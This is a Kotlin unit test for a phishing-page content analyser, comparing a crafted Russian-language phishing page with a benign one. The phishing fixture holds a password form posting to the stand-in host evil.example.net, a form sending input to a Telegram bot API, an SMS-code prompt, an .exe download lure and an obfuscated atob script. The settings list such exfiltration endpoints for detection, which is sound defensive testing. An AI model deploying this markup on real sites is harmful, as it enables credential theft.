package resigate.resigate.usecases

import org.jsoup.Jsoup
import resigate.resigate.domain.ContentTraits
import resigate.resigate.persistence.ContentTraitsEntity
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertTrue

class AnalyzePageTest {

    private val settings = ContentTraitsEntity(
        minBase64Length = 40,
        minImpersonatedResources = 2,
        maxPageSizeKb = 5120,
        frameSizePercent = 90.0,
        urgencyPhrases = listOf("будет заблокирован", "немедленно"),
        otpPhrases = listOf("код из SMS"),
        dangerousExtensions = listOf("exe", "msi"),
        trustedSsoDomains = listOf("esia.gosuslugi.ru"),
        exfiltrationEndpoints = listOf("api.telegram.org/bot"),
        brandDomains = listOf("siemens.com"),
    )

    @Test
    fun `phishing page triggers all content traits`() {
        val payload = "A".repeat(60)
        val html = """
            <html><body>
              <p>Ваш аккаунт будет заблокирован, действуйте немедленно</p>
              <img src="https://www.siemens.com/logo.png"><link rel="stylesheet" href="https://assets.siemens.com/s.css">
              <form action="https://evil.example.net/collect"><input type="password"></form>
              <form action="https://api.telegram.org/bot123/sendMessage"><input name="u"></form>
              <label>Введите код из SMS</label><input name="code">
              <a href="https://cdn.example.org/files/vpn-update.exe">Скачать</a>
              <iframe src="https://other.example.com/login" style="width:100%; height: 100vh"></iframe>
              <script>var s = atob("$payload"); document.write(s);</script>
            </body></html>
        """.trimIndent()

        val traits = analyzePage(Jsoup.parse(html, "https://siemens-support.ru/"), "siemens-support.ru", settings)

        assertEquals(
            listOf(
                ContentTraits.PasswordFormPresent,
                ContentTraits.FormActionToForeignDomain("evil.example.net"),
                ContentTraits.CredentialExfiltrationEndpoint(
                    "https://api.telegram.org/bot123/sendMessage", "api.telegram.org/bot"
                ),
                ContentTraits.OtpCodeRequested,
                ContentTraits.SuspiciousFileDownload("vpn-update.exe", "exe"),
                ContentTraits.UrgencyPhrases(listOf("будет заблокирован", "немедленно")),
                ContentTraits.FullPageForeignFrame("https://other.example.com/login"),
                ContentTraits.ObfuscatedScript,
                ContentTraits.ResourcesFromImpersonatedDomain("siemens.com", 2),
            ),
            traits
        )
    }

    @Test
    fun `ordinary page with same-site form and trusted SSO triggers nothing`() {
        val html = """
            <html><body>
              <p>Добро пожаловать</p>
              <img src="https://static.mysite.ru/logo.png">
              <form action="/search"><input name="q"></form>
              <form action="https://login.mysite.ru/auth"><input name="x"></form>
              <form action="https://esia.gosuslugi.ru/login"><input name="y"></form>
              <a href="/docs/report.pdf">Отчёт</a>
              <iframe src="https://www.youtube.com/embed/x" width="560" height="315"></iframe>
              <script>var a = 1; console.log(a);</script>
            </body></html>
        """.trimIndent()

        val traits = analyzePage(Jsoup.parse(html, "https://www.mysite.ru/"), "www.mysite.ru", settings)

        assertTrue(traits.isEmpty(), "Ожидался пустой список, получено: $traits")
    }
}
